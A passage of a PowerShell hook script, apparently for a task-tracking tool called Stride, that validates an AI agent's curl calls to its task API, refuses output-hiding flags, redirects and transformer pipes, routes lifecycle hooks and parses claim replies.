        elseif ($flagLong -ccontains $word) { }
        elseif ($valueLong -ccontains $word) { $expect = 'value' }
        elseif ($eq -gt 0 -and ($valueLong -ccontains $longName)) { }
        elseif ($word -ceq '-' -or $word -clike '--*') { return $false }
        elseif ($word.Length -ge 2 -and $word[0] -eq [char]'-') {
            $cluster = $word.Substring(1)
            for ($j = 0; $j -lt $cluster.Length; $j++) {
                $ch = $cluster[$j]
                $restOf = $cluster.Substring($j + 1)
                if ('sSfg'.IndexOf($ch) -ge 0) { continue }
                if ($ch -ceq [char]'o') {
                    $outs++
                    if ($restOf) { $target = $restOf } else { $expect = 'output' }
                    break
                }
                if ($ch -ceq [char]'X') {
                    if ($restOf) { if ($restOf -cne 'GET') { return $false } } else { $expect = 'method' }
                    break
                }
                # A value-taking short option consumes the rest of the cluster,
                # or the next word, so a value is never read as an option.
                if ($ch -ceq [char]'H') {
                    if (Test-StrideHeaderValueRefused $restOf) { return $false }
                    if (-not $restOf) { $expect = 'header' }
                    break
                }
                if ('Am'.IndexOf($ch) -ge 0) {
                    if (-not $restOf) { $expect = 'value' }
                    break
                }
                return $false
            }
        }
        else {
            $pos++
            if ($word -cmatch $urlRe) { $urlOk = $true }
        }
    }
    if ($expect -or $outs -ne 1 -or $api -ne 1 -or $pos -ne 1 -or -not $urlOk) { return $false }

    try { $root = ([System.IO.Path]::GetFullPath($ProjectDir)).TrimEnd('\', '/') } catch { return $false }
    # A backslash separates path parts only on Windows. Elsewhere it is an
    # ordinary filename character, so a backslash-spelled target would land
    # outside .stride/attachments/ (and its .gitignore): refused there, as the
    # bash twin refuses it (D403).
    if ([System.IO.Path]::DirectorySeparatorChar -eq [char]'/' -and $target.Contains('\')) { return $false }
    $t = $target.Replace('\', '/')
    $prefix = $root.Replace('\', '/') + '/.stride/attachments/'
    if (-not $t.StartsWith($prefix, [System.StringComparison]::Ordinal)) { return $false }
    $rest = $t.Substring($prefix.Length)
    $slash = $rest.IndexOf('/')
    if ($slash -lt 0) { return $false }
    $dir = $rest.Substring(0, $slash)
    $file = $rest.Substring($slash + 1)
    if ($dir -cnotmatch '\A[A-Za-z0-9_-]{1,64}\z') { return $false }
    # manifest.json in any letter case: APFS and NTFS fold case. The name must
    # not end in a dot either: Windows strips trailing dots, so manifest.json.
    # would open the manifest there (D403).
    if ($file -cnotmatch '\A[A-Za-z0-9_-]([A-Za-z0-9._-]{0,162}[A-Za-z0-9_-])?\z' -or $file -ieq 'manifest.json') { return $false }
    $strideDir = Join-Path $root '.stride'
    $adir = Join-Path $strideDir 'attachments'
    # No link anywhere on the path, the target file included. FileInfo reads
    # the link itself (a dangling one too) on both editions; -1 is "absent".
    foreach ($p in @($strideDir, $adir, (Join-Path $adir $dir), (Join-Path (Join-Path $adir $dir) $file))) {
        $attr = (New-Object System.IO.FileInfo($p)).Attributes
        if ([int]$attr -ne -1 -and ($attr -band [System.IO.FileAttributes]::ReparsePoint)) { return $false }
    }
    # A re-fetch only lands in a tree the claim hook made: its .gitignore must
    # already be a regular file, so the download can never be committed.
    $gi = Join-Path $adir '.gitignore'
    $giAttr = (New-Object System.IO.FileInfo($gi)).Attributes
    if ([int]$giAttr -eq -1 -or ($giAttr -band [System.IO.FileAttributes]::ReparsePoint) -or ($giAttr -band [System.IO.FileAttributes]::Directory)) { return $false }
    return $true
}

function Get-StrideUnsafeCurlKind {
    param([string]$Cmd)

    # --- Cheap prefilter on the RAW text ---
    # Both literals must appear before any work is done. This is a prefilter
    # ONLY -- deliberately on the raw text, because a legitimate
    # `curl -sS "$U/api/tasks/next"` carries the endpoint inside quotes and
    # would be filtered out if this ran on the quote-blanked text. It decides
    # nothing; the curl-in-command-position confirmation below decides.
    #
    # -cnotlike, not -notlike: PowerShell's -like family is case-INSENSITIVE by
    # default, which would put `CURL` and `/API/TASKS/` in scope here while the
    # bash half's `case` left them out. Every other Stride-URL test in this file
    # already uses -cnotlike for exactly that reason.
    if ($Cmd -cnotlike '*/api/tasks/*') { return '' }
    if ($Cmd -cnotlike '*curl*')        { return '' }

    # (W2522) The one sanctioned -o: a manual re-fetch of a task attachment
    # into .stride/attachments/. Judged on the whole command, and only a single
    # simple curl with no pipe or redirect passes, so the remaining rules have
    # nothing left to judge when this returns early.
    if (Test-StrideAttachmentCurlExempt $Cmd) { return '' }

    # Heredoc bodies are payload, not command shape. Bounded for the same reason
    # as the bash half -- the quote walk is superlinear and a PreToolUse hook
    # killed on a timeout fails OPEN -- and with the same measured ceiling of
    # 4,000 rather than the 20,000 an earlier revision used, which did not bound
    # the work at all. Past the ceiling BOTH the strip and the quote blanking
    # are skipped: skipping only the strip was not monotone, because the
    # blanking scanner carries quote state that an apostrophe in an unstripped
    # heredoc body can flip, blanking a real -o on a later line.
    $oversize = ($Cmd.Length -gt 4000)
    if ($oversize) {
        $scan = $Cmd
    } else {
        $scan = Remove-StrideHeredocBodies $Cmd
    }

    # Judge SHAPE only outside quotes. Quoted spans are BLANKED rather than
    # deleted so adjacency is preserved and a flag cannot be manufactured by
    # splicing two sides of a removed string together. Backslash escapes are
    # modelled. Newlines/tabs flattened first so a multi-line command is one line.
    # Join backslash-newline CONTINUATIONS first: a continued command is one
    # command, and splitting it at its line breaks would shatter it into
    # fragments and lose the flag that follows.
    $joined = $scan -replace '\\\r?\n[ \t]*', ' '
    # Tabs become spaces, but NEWLINES ARE KEPT: a newline is a command
    # separator in shell exactly as `;` is. Flattening it away was a real defect
    # in both directions -- it merged a curl with an unrelated neighbour, and it
    # hid a curl behind one so an unsafe curl on line two was never judged.
    $joined = $joined -replace "`t", ' '

    # Blank quoted spans PER LINE, so quote state resets at each newline -- the
    # correct reading once continuations are already joined above.
    $blankLine = {
        param([string]$Line)
        $b = [System.Text.StringBuilder]::new()
        $q = ''
        $i = 0
        while ($i -lt $Line.Length) {
            $c = $Line[$i]
            if ($q -eq '') {
                if ($c -eq '\') { [void]$b.Append(' '); $i += 2; continue }
                if ($c -eq "'") { $q = 's'; [void]$b.Append(' '); $i++; continue }
                if ($c -eq '"') { $q = 'd'; [void]$b.Append(' '); $i++; continue }
                [void]$b.Append($c); $i++
            } elseif ($q -eq 's') {
                if ($c -eq "'") { $q = '' }
                [void]$b.Append(' '); $i++
            } else {
                if ($c -eq '\') { [void]$b.Append(' '); $i += 2; continue }
                if ($c -eq '"') { $q = '' }
                [void]$b.Append(' '); $i++
            }
        }
        return $b.ToString()
    }

    if ($oversize) {
        # Stateless above the ceiling -- see the note above.
        $flat = $joined
    } else {
        $flat = (($joined -split '\r?\n') | ForEach-Object { & $blankLine $_ }) -join "`n"
    }

function Get-StrideGuardEscapedGtBlanked {
    # A `>` the shell never reads as an operator, neutralised so no walk reads it
    # as one either. `--data-urlencode n=a\>` hands curl a LITERAL `>` and
    # redirects nothing; the scope walk used to blank the word after it (the URL,
    # when it stands there) and the redirect rule used to call it a redirect.
    #
    # ODD/EVEN is the distinction a `-replace` cannot make: `\>` is a literal
    # `>`, while `\\>` is an escaped BACKSLASH followed by a real operator. Only
    # an odd run of backslashes escapes the `>`, so the run has to be counted.
    #
    # Length-preserving, like every other pass over this view: the escaping
    # backslash and the `>` become two spaces, so the raw/blanked pairing offsets
    # still line up. Quote state is untouched -- a backslash is blanked only when
    # a `>` follows it, never when a quote does.
    param([string]$Text)
    $out = [System.Text.StringBuilder]::new($Text)
    $n = $Text.Length
    $i = 0
    while ($i -lt $n) {
        if ($Text[$i] -ne '\') { $i++; continue }
        $k = 0
        while ($i + $k -lt $n -and $Text[$i + $k] -eq '\') { $k++ }
        if (($k % 2) -eq 1 -and $i + $k -lt $n -and $Text[$i + $k] -eq '>') {
            $out[$i + $k - 1] = ' '
            $out[$i + $k]     = ' '
        }
        $i = $i + $k
    }
    return $out.ToString()
}

    # Neutralise every backslash-escaped `>` before either consumer sees it:
    # the Rule 3 scope test below reads $joined, and $flat -- which Rule 3 itself
    # walks -- was derived from it above. One pass, both walks. This closes a
    # MEASURED false permit: an escaped `>` standing before the URL made the
    # scope replace erase the URL as though it were a redirect target, scope went
    # false, Rule 3 was skipped, and a genuine `> r.json` after it was permitted
    # -- the D306 shape returning by another route.
    $joined = Get-StrideGuardEscapedGtBlanked -Text $joined
    $flat   = Get-StrideGuardEscapedGtBlanked -Text $flat

    # --- Rule 3 scope: is /api/tasks/ present OUTSIDE every redirect target? --
    # The prefilter above answers "does /api/tasks/ appear anywhere at all", on
    # the RAW text and for the reason stated there. Rule 3 needs a strictly
    # narrower answer, because `curl https://example.com/x >
    # /tmp/api/tasks/9/complete` is an ordinary curl whose OUTPUT PATH resembles
    # the API, and refusing it is the false positive that teaches an agent to
    # route around the guard.
    #
    # Computed ONCE, here, on $joined -- heredoc bodies stripped and
    # continuations joined, but NOT quote-blanked. THAT BASIS IS LOAD-BEARING.
    # Asking this of the blanked segments instead makes every Stride curl whose
    # URL is quoted invisible to Rule 3 -- the shape the skills document, so the
    # rule would permit precisely the call it exists to refuse. Rules 1 and 2
    # never re-derive Stride-ness; they take it from the prefilter and judge only
    # shape on blanked text. This is as close to that as a rule about redirect
    # TARGETS can get.
    #
    # `>[ |>]*[^ ]*` erases each redirect operator together with its TARGET WORD
    # and nothing else: the operator, any run of following spaces, pipes or '>'
    # characters, then the one word that is the target. A LITERAL space, not
    # \s -- the bash half terminates a target word on a space only, and $joined
    # still carries newlines.
    #
    # -clike, matching the prefilter's -cnotlike above: PowerShell's -like family
    # is case-INSENSITIVE by default, which would widen scope to /API/TASKS/.
    #
    # Above the ceiling it is forced true, so the oversized path stays monotone
    # with the note above: it may only add matches, never remove one.
    if ($oversize) {
        $inScope = $true
    } else {
        $inScope = (($joined -creplace '>[ |>]*[^ ]*', ' ') -clike '*/api/tasks/*')
    }

    # --- Split into COMMAND SEGMENTS ---
    # `;`, `&&` and `||` end one command and begin another. Judging the whole
    # string instead is how a flag belonging to an unrelated neighbour gets
    # attributed to the curl: `curl ... | tee r.json && gcc -o app` carries a -o
    # that is not curl's, and refusing it names a flag the agent's curl does not
    # have. A pipeline stays INSIDE its segment, because `| tee` and `| jq`
    # genuinely are part of the curl's own command.
    $segments = [regex]::Split($flat, '&&|\|\||;|\r?\n')

    foreach ($seg in $segments) {
        # Is curl the actual COMMAND of some stage of this segment? A mere
        # mention is not enough -- that is what let `grep -o "curl.*/api/tasks/"`
        # be refused as a Stride curl.
        $isCurl = $false
        foreach ($stage in ($seg -split '\|')) {
            if ((Get-StrideGuardCmdWord $stage) -ceq 'curl') { $isCurl = $true }
        }
        if (-not $isCurl) { continue }

        # --- Rule 1: never -o / --output / -O ---
        # Token-wise, because curl CLUSTERS short options and ATTACHES values:
        # `-o out.json`, `-oout.json` and `-sSo out.json` are all the output
        # flag. `-O`/`--remote-name` is included deliberately: it likewise takes
        # the body off stdout. Judging only a curl segment is what makes that
        # safe -- `gcc -O2` and `rustc -O` are different commands, never reached.
        foreach ($tok in ($seg -split '\s+')) {
            if ($tok -eq '') { continue }
            if ($tok -ceq '--output' -or $tok -clike '--output=*' -or
                $tok -clike '--output/*') {
                return 'flag'
            }
            if ($tok -ceq '--remote-name') { return 'remote' }
            if ($tok -clike '--*') { continue }
            if ($tok -clike '-*') {
                if ($tok -cmatch '^-([A-Za-z]+)') {
                    if ($Matches[1] -cmatch 'o') { return 'flag' }
                    if ($Matches[1] -cmatch 'O') { return 'remote' }
                }
            }
        }

        # --- Rule 2: never pipe into a transformer ---
        $stages = @($seg -split '\|')
        for ($s = 1; $s -lt $stages.Count; $s++) {
            $word = Get-StrideGuardCmdWord $stages[$s]
            # -ccontains, not -contains: the bash half compares with [ = ],
            # which is case-sensitive, so `| JQ` must not match here either.
            if ($StrideGuardTransformers -ccontains $word) { return 'pipe' }
        }

        # --- Rule 3: never redirect stdout away from the pipeline ---
        # A stdout redirect takes the body off stdout exactly as -o does -- the
        # same failure in different syntax, and the one form the first two rules
        # left open.
        #
        # A '>' is a STDOUT redirect UNLESS a file descriptor other than 1 stands
        # as its own word immediately before it, which is how the shell reads it.
        # `2>`, `2>>`, `2>&1` and `3>` leave the body on stdout, so refusing them
        # would be a false positive -- and a false positive here teaches an agent
        # to route around the guard rather than to fix the call. `>&2` IS
        # refused: it moves the body to stderr, the same blindness by a different
        # route, and it needs no special case.
        #
        # Where stride-hook.sh walks the segment one '>' at a time with parameter
        # expansion, this half ERASES every PERMITTED fd redirect and asks
        # whether a '>' survives. Same verdict on every shape that half pins:
        # `2>>` is consumed by one match, so its adjacency flag needs no
        # counterpart here; a 9-digit run cannot match at all and so lands on the
        # REFUSING side exactly as the 8-digit cap does there; and
        # `2> >(tee err.log)` is refused, the same residual false positive that
        # half documents. A .NET regex is the right tool on this side -- the
        # constraints that pushed the other half away from one do not exist here,
        # and the engine is identical on PowerShell 5.1 and 7.
        #
        #   (?<![^ ])   the digits stand as their own word: start of segment, or
        #               preceded by a space. A LITERAL space, not \s.
        #   (?!1>)      fd 1 IS stdout, so `1>` and `1>>` are never erased.
        #   [0-9]{1,8}  digits that are not their own word are not a descriptor,
        #               so `.../api/tasks/1>out.json` is still refused.
        #   >>?         `2>` and `2>>` are one permitted redirect each.
        #
        # Gated on $inScope so a redirect TARGET that merely resembles an API
        # path is not read as a Stride call, and placed LAST so any segment that
        # already returned under Rule 1 or Rule 2 keeps the message it renders
        # today.
        if ($inScope) {
            if ((($seg -creplace '(?<![^ ])(?!1>)[0-9]{1,8}>>?', ' ') -clike '*>*')) {
                return 'redirect'
            }
        }
    }

    return ''
}

# Refuse the pending Bash call with a STATIC message: the block decision on
# stdout, the same text on stderr, exit 2.
function Deny-StrideCommand {
    param([string]$Message)
    $payload = [ordered]@{ decision = 'block'; reason = $Message }
    Write-Output ($payload | ConvertTo-Json -Compress)
    [Console]::Error.WriteLine("stride-hook: $Message")
    exit 2
}

if ($Phase -eq 'pre') {
    $guardKind = Get-StrideUnsafeCurlKind $Command
    if ($guardKind) {
        if ($guardKind -eq 'remote') {
            $guardMsg = 'Refused: this Stride API curl uses -O/--remote-name, which writes the body to a file instead of stdout. The Stride hook reads that response to capture your file diff and refresh the env cache, so the diff is dropped silently and the task completes with an empty changed_files and no error. The rule is stated for -o/--output, and -O is refused for the same reason rather than as a separate rule: it takes the body off stdout. Use: curl ... | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"'
        } elseif ($guardKind -eq 'flag') {
            $guardMsg = 'Refused: this Stride API curl uses -o/--output, which removes the response from stdout. The Stride hook reads that response to capture your file diff and refresh the env cache, so hiding it drops the diff silently and the task completes with an empty changed_files and no error. Convention: never -o/--output, never pipe into a transformer (jq, head, awk, grep, sed), always pipe into tee -- this guard refuses the first two and cannot require the third. Use: curl ... | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"'
        } elseif ($guardKind -eq 'redirect') {
            # NOTE for Windows PowerShell 5.1: this is the first refusal message
            # in either half containing '<', '>' or '&'. 5.1's ConvertTo-Json
            # escapes those as \u003c / \u003e / \u0026 where PowerShell 7 does
            # not. Any JSON reader decodes them back, so the block decision is
            # identical -- but the suite asserts this wording on STDERR, which is
            # written raw below, because a '>'-bearing needle asserted against
            # stdout would be green on a 7 host and red on a 5.1 one.
            $guardMsg = 'Refused: this Stride API curl redirects stdout away from the pipeline (>, >>, 1>, &>, &>> or >&2), which removes the response from stdout. The Stride hook reads that response to capture your file diff and refresh the env cache, so the diff is dropped silently and the task completes with an empty changed_files and no error. Redirecting stderr alone is fine: 2> and 2>&1 leave the body on stdout, and stdout is the only stream the hook reads. Use: curl ... | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"'
        } else {
            $guardMsg = 'Refused: this Stride API curl pipes into a transformer (jq, head, awk, grep or sed), which alters or truncates what the Stride hook reads from stdout. The hook needs the response verbatim to capture your file diff and refresh the env cache, so the diff is dropped silently and the task completes with an empty changed_files and no error. tee is the one blessed pipe, because it passes stdout through unchanged. Use: curl ... | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"'
        }
        Deny-StrideCommand $guardMsg
    }
}

# --- Determine which Stride hook to run (D220) ---
# Routing:
#   post + /api/tasks/claim        → before_doing
#   pre  + /api/tasks/:id/complete → after_doing  (blocks completion if it fails)
#   post + /api/tasks/:id/complete → before_review
#   post + /api/tasks/:id/mark_reviewed → after_review
#
# Get-StrideRoute is the ONLY place the command text is inspected for routing: it
# requires the call to actually ISSUE the request rather than merely mention it.
# The after-goal gate below reads $StrideRoute.Endpoint so the two cannot drift.

$StrideRoute = Get-StrideRoute -Phase $Phase -CommandText $Command
$HookName = $StrideRoute.HookName

# (D481) The router reads one lifecycle call per command, so a command that sends
# two or more is refused here, before anything is sent, whether or not its first
# call was routed. The message is static and never echoes the command. Windows
# PowerShell 5.1 escapes its '<' and '>' in the JSON; see the note in the guard
# above.
if ($Phase -eq 'pre' -and (Get-StrideLifecycleCallCount $Command) -ge 2) {
    Deny-StrideCommand 'Refused: this command sends more than one Stride lifecycle call (claim, complete or mark_reviewed). The Stride hook routes one call per command, so every call after the first would skip its hook sections and lose its changed_files diff with no error. Nothing was sent. Send each call as its own command, one Bash call each, and read its response before sending the next. Use: curl -sS -X PATCH "$STRIDE_API_URL/api/tasks/<id>/complete?response_view=slim" -H "Authorization: Bearer $T" -H ''Content-Type: application/json'' -d @payload.json | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"'
}

# (D473) A lifecycle call the router could not read is refused here, before it is
# sent: letting it through skips its sections and loses its diff with no error.
# Windows PowerShell 5.1 escapes the message's '<' and '>' in the JSON; see the
# note in the guard above.
if ($Phase -eq 'pre' -and -not $StrideRoute.Endpoint -and (Get-StrideUnroutedLifecycle $Command)) {
    Deny-StrideCommand 'Refused: this command sends a Stride lifecycle call (claim, complete or mark_reviewed) in a form the Stride hook cannot route, so its hook sections would be skipped and its changed_files diff lost with no error. Nothing was sent. The usual causes are a command substitution in the URL, a substitution or a multi-line payload before the URL, quotes inside an earlier substitution, and an apostrophe in a comment. Put the URL before the payload, as a literal or as a quoted variable base followed by the literal path, keep the payload in a file, and read any other value from a helper script in its own unquoted assignment first. Use: T=$(/path/to/token.sh); curl -sS -X PATCH "$STRIDE_API_URL/api/tasks/<id>/complete?response_view=slim" -H "Authorization: Bearer $T" -H ''Content-Type: application/json'' -d @payload.json | tee "$CLAUDE_PROJECT_DIR/.stride/.last-api-response.json"'
}

# (D484) A completion whose payload file the server would refuse with a 422 is
# refused here, before after_doing runs: a refused completion still runs
# after_doing, which often commits, so each retry lands on a new commit. The
# twin of the same guard in stride-hook.sh, with the same message. Only a
# literal @file payload is read; the message names fields, never values.
# (W3028) A payload file that is missing, or empty (no character but blanks),
# is left for the server to judge, as it was before this guard.
if ($Phase -eq 'pre' -and $HookName -ceq 'after_doing') {
    $cpCwd = ''
    try {
        $cpIn = $RawInput | ConvertFrom-Json
        $cpCwd = [string](Get-StrideJsonField $cpIn 'cwd')
    } catch { $cpCwd = '' }
    if (-not $cpCwd) { $cpCwd = $ProjectDir }
    $cpFile = Get-StrideCompletionPayloadFile $Command $cpCwd
    if ($cpFile -and (Test-Path -LiteralPath $cpFile -PathType Leaf) -and
        -not [string]::IsNullOrWhiteSpace((Get-Content -LiteralPath $cpFile -Raw -Encoding UTF8 -ErrorAction SilentlyContinue))) {
        $cpBad = Get-StrideCompletionPayloadProblems $cpFile
        if ($cpBad) {
            Deny-StrideCommand ("Refused: the Stride server would refuse this completion's payload with a 422, and a refused completion still runs after_doing, which often commits. Nothing was sent and no hook ran. Fix: $cpBad. An explorer_result or reviewer_result with dispatched false takes a reason from: no_subagent_support, small_task_0_1_key_files, trivial_change_docs_only, self_reported_exploration, self_reported_review. A workflow_steps entry needs a name; dispatched true needs an integer duration_ms, dispatched false a reason; a reason_code is one of: decision_matrix_skip, ran_inline, hook_body_empty, subsumed_by_task_spec, folded_into_prior_step, matrix_deviation.")
        }
    }
}

# Not a Stride API call — exit cleanly
if (-not $HookName) { exit 0 }

# --- (D511) The claim reply inside a claim command's mixed output ---
# The twin of the same section in stride-hook.sh, whose comments hold the
# reasons: find the one claim reply in what THIS call printed, before anything
# reads it, and warn when the claim ends without its id. Never reads the
# canonical response file, which survives across calls (D226).

# Byte-identical to STRIDE_CLAIM_WARNING in stride-hook.sh.
$script:StrideClaimWarning = "Stride: the hook could not save a claim id from this claim command. If the claim succeeded, it gets no heartbeats and no step events, so it can expire during the work, and its .stride/.task-<IDENTIFIER>.json may be missing. To repair it, check that TASK_ID in .stride-env-cache is this task's id, then append TASK_CLAIM_ID='<claim_id>' there with the claim_id from this claim's own reply, only if it is a whole number (digits only). Next time, let the claim command print nothing but the reply."

# Walks the object whose first key opens after part $Index of the text split on
# `"`. Returns the part it closes in and the offset just past it; Part is 0
# when it is not JSON and -1 when the text ends first.
function Find-ClaimObjectEnd {
    param([string[]]$Parts, [int]$Index)
    $last = $Parts.Count - 1
    $depth = 1
    $k = $Index
    while ($true) {
        # A string: parts $k+1 on, up to the first quote that is not escaped.
        for ($k++; $k -lt $last; $k++) {
            if ($Parts[$k].IndexOf([char]10) -ge 0) { return @{ Part = 0; End = 0; At = $k } }
            $slashes = $Parts[$k].Length - $Parts[$k].TrimEnd([char]92).Length
            if ($slashes % 2 -eq 0) { break }
        }
        if ($k -ge $last) { return @{ Part = -1; End = 0; At = $k } }
        $k++
        $t = $Parts[$k]
        if ($t -cnotmatch '\A[ \t\r\n]*[\]:,}]') {
            $atEnd = ($k -eq $last -and $t -cmatch '\A[ \t\r\n]*\z')
            return @{ Part = $(if ($atEnd) { -1 } else { 0 }); End = 0; At = $k }
        }
        for ($j = 0; $j -lt $t.Length; $j++) {
            $c = $t[$j]
            if ($c -eq '{' -or $c -eq '[') { $depth++ }
            elseif ($c -eq '}' -or $c -eq ']') {
                $depth--
                if ($depth -eq 0) { return @{ Part = $k; End = $j + 1; At = $k } }
            }
            elseif ("-+0123456789.eEtrufalsn:, `t`r`n".IndexOf($c) -lt 0) { return @{ Part = 0; End = 0; At = $k } }
        }
        if ($k -ge $last) { return @{ Part = -1; End = 0; At = $k } }
        if ($t -cnotmatch '[{,:\[][ \t\r\n]*\z') { return @{ Part = 0; End = 0; At = $k } }
    }
}

# Every top-level JSON object in the text, raw, and whether one was broken.
# An object inside a broken or cut-off one is never returned.
function Get-ClaimJsonObject {
    param([string]$Text)
    $parts = $Text.Split([char]34)
    $found = @()
    $cut = $false
    $strict = $false
    $spent = 0
    $limit = 20 * $parts.Count
    $i = 0
    while ($i -lt $parts.Count - 1) {
        $m = [regex]::Match($parts[$i], '\{[ \t\r\n]*\z')
        if ($m.Success) {
            $pre = $parts[$i].Substring(0, $m.Index)
            $lineStart = if ($pre) { $pre.EndsWith("`n", [StringComparison]::Ordinal) } else { $i -eq 0 }
            $nested = ($pre -cmatch '[:,\[][ \t\r\n]*\z' -and $pre -cmatch '\A[\]\[{},:+0-9.eEtrufalsn \t\r\n-]*\z')
            if ($nested) { $strict = $true; $cut = $true }
            elseif ($lineStart -or -not $strict) {
                $end = Find-ClaimObjectEnd -Parts $parts -Index $i
                if ($end.Part -gt 0 -and $parts[$end.Part].Substring($end.End) -cmatch '\A[ \t\r\n]*[\]},:]') {
                    $strict = $true
                    $cut = $true
                    $parts[$end.Part] = $parts[$end.Part].Substring($end.End)
                    $i = $end.Part
                    continue
                }
                if ($end.Part -gt 0) {
                    $raw = @($parts[$i].Substring($m.Index))
                    if ($end.Part - $i -gt 1) { $raw += $parts[($i + 1)..($end.Part - 1)] }
                    $raw += $parts[$end.Part].Substring(0, $end.End)
                    $found += ($raw -join '"')
                    $parts[$end.Part] = $parts[$end.Part].Substring($end.End)
                    $i = $end.Part
                    continue
                }
                $strict = $true
                $cut = $true
                # A failed walk may read far, so stop once such walks have read
                # the text 20 times over.
                $spent += $end.At - $i
                if ($spent -gt $limit) { break }
            }
        }
        $i++
    }
    return @{ Objects = $found; Cut = $cut }
}

# A named member of a parsed object, or $null when it is absent. The names are
# piped because {} has none, and the comma keeps a one-item array an array.
function Get-ClaimMember {
    param($Object, [string]$Name)
    if ($Object -isnot [PSCustomObject]) { return $null }
    if (@($Object.PSObject.Properties | ForEach-Object { $_.Name }) -cnotcontains $Name) { return $null }
    if ($Object.$Name -is [array]) { return , $Object.$Name }
    return $Object.$Name
}

# Whether the object reports an error: a null, false or empty member does not.
function Test-ClaimFailed {
    param($Object)
    foreach ($name in @('error', 'errors')) {
        $v = Get-ClaimMember $Object $name
        if ($null -eq $v -or (($v -is [bool] -or $v -is [string]) -and -not $v)) { continue }
        if ($v -is [array] -and $v.Count -eq 0) { continue }
        if ($v -is [PSCustomObject] -and @($v.PSObject.Properties).Count -eq 0) { continue }
        return $true
    }
    return $false
}

function Test-ClaimNumber {
    param($Value)
    return (($Value -is [int]) -or ($Value -is [long]) -or ($Value -is [double]) -or ($Value -is [decimal]))
}

# Reads a claim command's whole output. Kind is one of reply (it carries a
# claim_id), reply-old (an older server's), refused (the server's error body)
# and unreadable; Raw is the JSON to keep; Clean says the output was that one
# document and nothing else.
function Get-ClaimOutputKind {
    param([string]$Text)
    $doc = $null
    $clean = $false
    if ($Text -and $Text.Trim()) { try { $doc = $Text | ConvertFrom-Json; $clean = $true } catch { $clean = $false } }
    # The pipeline unwraps a one-item array, which jq does not read as a reply.
    if ($clean -and $Text.TrimStart().StartsWith('[', [StringComparison]::Ordinal)) {
        return @{ Kind = 'unreadable'; Raw = ''; Clean = $false; ClaimId = '' }
    }
    if ($clean) {
        $kind = 'unreadable'
        $dataId = Get-ClaimMember (Get-ClaimMember $doc 'data') 'id'
        $bareId = Get-ClaimMember $doc 'id'
        $cid = Get-ClaimMember $doc 'claim_id'
        if ($null -ne $cid -and ($null -ne $dataId -or $null -ne $bareId)) { $kind = 'reply' }
        elseif ($null -ne $dataId) { $kind = 'reply-old' }
        elseif ($null -eq $bareId -and $null -eq $cid -and (Test-ClaimFailed $doc)) { $kind = 'refused' }
        return @{ Kind = $kind; Raw = $Text; Clean = $true; ClaimId = [string]$cid }
    }
    # Mixed output is judged more strictly than a lone document; see the bash
    # twin. The same reply printed twice is one reply, and an error body after
    # the reply means the reply is not this call's.
    $none = @{ Kind = 'unreadable'; Raw = ''; Clean = $false; ClaimId = '' }
    $scan = Get-ClaimJsonObject -Text $Text
    $reply = $null
    $replyKey = ''
    $lastError = $null
    $refusedLast = $false
    foreach ($raw in $scan.Objects) {
        $o = $null
        $refusedLast = $false
        try { $o = $raw | ConvertFrom-Json } catch { continue }
        $id = Get-ClaimMember (Get-ClaimMember $o 'data') 'id'
        $cid = Get-ClaimMember $o 'claim_id'
        if ((Test-ClaimNumber $id) -and
            ((Test-ClaimNumber $cid) -or ((Get-ClaimMember (Get-ClaimMember $o 'hook') 'name') -ceq 'before_doing'))) {
            $key = "$id $cid"
            if ($null -ne $reply -and $key -cne $replyKey) { return $none }
            if ($null -eq $reply) {
                $replyKey = $key
                $reply = @{ Kind = $(if ($null -eq $cid) { 'reply-old' } else { 'reply' }); Raw = $raw; Clean = $false; ClaimId = [string]$cid }
            }
            $lastError = $null
        } elseif ($null -eq $cid -and (Test-ClaimFailed $o)) {
            $lastError = $raw
            $refusedLast = $true
        }
    }
    if ($null -ne $reply) { if ($null -eq $lastError) { return $reply } else { return $none } }
    if ($refusedLast -and -not $scan.Cut) { return @{ Kind = 'refused'; Raw = $lastError; Clean = $false; ClaimId = '' } }
    return $none
}

# The file the harness moved this call's large output to, or ''. Only a notice
# that OPENS the output is believed.
function Get-ClaimPersistedOutputFile {
    param([string]$Text)
    foreach ($line in ($Text -split "`n")) {
        if ($line -cmatch '\A[ \t]*(<persisted-output>)?[ \t\r]*\z') { continue }
        if ($line -cmatch '\A[ \t]*(Output too large[^/]*)?Full output saved to: *"?(/.*?|[A-Za-z]:[\\/].*?)"?[ \t\r]*\z') {
            $path = $Matches[2]
            if (Test-Path -LiteralPath $path -PathType Leaf) { return $path }
        }
        return ''
    }
    return ''
}

# Sets $script:ClaimOutputKind and returns the hook input to use from here on:
# the same input, or one holding the claim reply alone when other text
# surrounded it. The identity gate is untouched and still decides.
$script:ClaimOutputKind = ''
$script:ClaimWarningDue = $false
function Convert-ClaimHookInput {
    param([string]$InputJson)
    $script:ClaimOutputKind = 'unreadable'
    $in = $InputJson | ConvertFrom-Json
    $resp = Get-ClaimMember $in 'tool_response'
    $text = ''
    if ($resp -is [string]) { $text = $resp }
    elseif ($resp -is [PSCustomObject]) {
        if (@($resp.PSObject.Properties.Name) -ccontains 'stdout') { $text = [string]$resp.stdout }
        else { $text = $resp | ConvertTo-Json -Depth 100 -Compress }
    }
    if (-not $text) { return $InputJson }
    $file = Get-ClaimPersistedOutputFile -Text $text
    if ($file) { $text = [IO.File]::ReadAllText($file, [Text.Encoding]::UTF8) }
    $found = Get-ClaimOutputKind -Text $text
    if ($found.Kind -ceq 'reply') {
        # A new claim always has a new id: the cached one means the command
        # printed an earlier claim's reply and none of its own.
        $known = (Read-HeartbeatCache).ClaimId
        if ($known -and $known -ceq $found.ClaimId) { $found = @{ Kind = 'unreadable'; Raw = ''; Clean = $false; ClaimId = '' } }
    }
    if ($found.Clean) {
        $script:ClaimOutputKind = $found.Kind
        if (-not $file) { return $InputJson }
    }
    $in.tool_response = [PSCustomObject]@{ stdout = $found.Raw }
    $new = $in | ConvertTo-Json -Depth 100 -Compress
    $script:ClaimOutputKind = $found.Kind
    return $new
}

# Whether this claim ends without its id in the env cache.
function Test-ClaimIdLost {
    param([string]$ClaimId)
    if ($script:ClaimOutputKind -ceq 'reply-old' -or $script:ClaimOutputKind -ceq 'refused') { return $false }
    return (-not ($ClaimId -and (Read-HeartbeatCache).ClaimId -ceq $ClaimId))
}

# Adds the warning at the root of the section's JSON, or prints it alone.
function Add-ClaimWarningJson {
